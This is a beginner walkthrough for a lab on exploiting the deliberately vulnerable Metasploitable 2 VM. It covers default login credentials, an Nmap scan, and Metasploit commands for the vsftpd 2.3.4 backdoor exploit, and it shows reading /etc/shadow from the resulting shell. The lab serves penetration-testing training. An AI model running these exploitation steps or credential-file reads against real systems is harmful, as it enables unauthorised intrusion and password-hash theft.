# Metasploitable 2 — Beginner’s Lab

**A step-by-step beginner-friendly walkthrough for using Metasploit against Metasploitable 2 (VM) — perfect for practicing exploitation and Meterpreter basics.**

## Introduction

Metasploitable 2 is an intentionally vulnerable virtual machine designed to help students and security enthusiasts practice penetration testing, exploit development, and post-exploitation techniques in a safe, legal environment. This guide provides a beginner-friendly, step-by-step walkthrough using Metasploit to discover and exploit vulnerabilities on Metasploitable 2.

> **Important:** Only use Metasploitable 2 in isolated test environments you own or have explicit permission to test. Never run attacks against networks or systems you do not own.

## What You Need

*   A host machine capable of running a VM (VMware Player, VMware Workstation, or VirtualBox).
*   The Metasploitable 2 VM image (VMware format). Download from: [SourceForge](http://sourceforge.net/projects/metasploitable/files/Metasploitable2/).
*   Kali Linux (or any distro with Metasploit) or a machine with Metasploit installed.

## Getting Started: Booting Metasploitable 2

1.  Download the Metasploitable 2 archive and unzip it.
2.  Open the VM in VMware Player or VirtualBox.
3.  Boot the VM and log in with the default credentials:
    *   **User:** `msfadmin`
    *   **Password:** `msfadmin`

Now the vulnerable VM is up and running.

## Lab Objective

Practice scanning and exploiting a vulnerable service on Metasploitable 2 using Nmap and Metasploit. In this example, we target a backdoored version of `vsftpd` that ships with Metasploitable 2.

## Step 1 — Reconnaissance (Scan the VM)

Use a port scanner such as Nmap or Masscan from your attacker machine (Kali) to find open ports and services.

**Example Nmap command:**

```bash
nmap -sC -sV --top-ports 20 <METASPLOITABLE_IP>
```

Look for FTP (21), SSH (22), HTTP (80), and other services. Note the IP address of the Metasploitable VM and any interesting service banners.

## Step 2 — Identify an Exploit

Once you spot an interesting service (for example, `vsftpd 2.3.4` with a suspicious banner), you can search for matching exploits inside Metasploit:

```bash
msfconsole
search vsftpd
```

If an exploit is found (e.g., `exploit/unix/ftp/vsftpd_234_backdoor`), select it:

```bash
use exploit/unix/ftp/vsftpd_234_backdoor
show options
```

## Step 3 — Configure the Exploit

Set the target (`RHOST`) to your Metasploitable VM’s IP address and any other options shown by `show options`:

```bash
set RHOST <METASPLOITABLE_IP>
set RPORT 21         # usually default for FTP
```

Verify other settings (payload, `LHOST` if using a reverse shell) and then run the exploit:

```bash
exploit
```

## Example Outcome

In this lab, we successfully exploited the `vsftpd_234_backdoor` and obtained a shell. From the shell, we were able to read sensitive files, such as `/etc/shadow`:

```bash
cat /etc/shadow
```

This demonstrates how quickly an unpatched service can lead to full compromise.

## Learn More

Metasploitable 2 contains many different vulnerabilities — take time to explore and practice Meterpreter features (file system navigation, privilege escalation, pivoting, persistence, and post-exploitation modules).

A useful official guide is Rapid7’s Metasploitable documentation (search for "Metasploitable 2 guide" on the Rapid7 community).

If you want an in-depth reference to Metasploit, consider *"Metasploit: The Penetration Tester's Guide"*.
